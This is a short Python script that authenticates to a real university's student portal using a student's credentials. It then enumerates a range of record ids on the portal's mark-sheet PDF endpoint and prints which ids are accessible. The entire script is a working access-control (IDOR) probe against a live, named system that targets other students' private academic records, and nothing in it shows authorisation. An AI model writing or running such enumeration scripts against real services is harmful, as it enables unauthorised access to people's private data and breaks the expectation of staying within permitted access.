import os
import requests

AUTH_URL = "https://academic.iiitbhopal.ac.in/abctdefoghikjklemnoncba"
BASE_URL = "https://academic.iiitbhopal.ac.in/api/StudentPortal/GetMarkSheetPdf?FormNo=250158&id="

auth_res = requests.post(
    AUTH_URL,
    headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/x-www-form-urlencoded"},
    data={
        "grant_type": "password",
        "username": os.environ["UPSTREAM_USERNAME"],
        "password": os.environ["UPSTREAM_PASSWORD"],
        "usertype": "Student",
    },
    timeout=30,
)
auth_res.raise_for_status()
token = auth_res.json()["access_token"]

headers = {"Accept": "application/json, text/plain, */*", "Authorization": f"bearer {token}"}

for pid in range(55431, 56431, 10):
    r = requests.get(f"{BASE_URL}{pid}", headers=headers, timeout=30)
    print(f"id={pid} -> HTTP {r.status_code} ({r.status_code == 200})")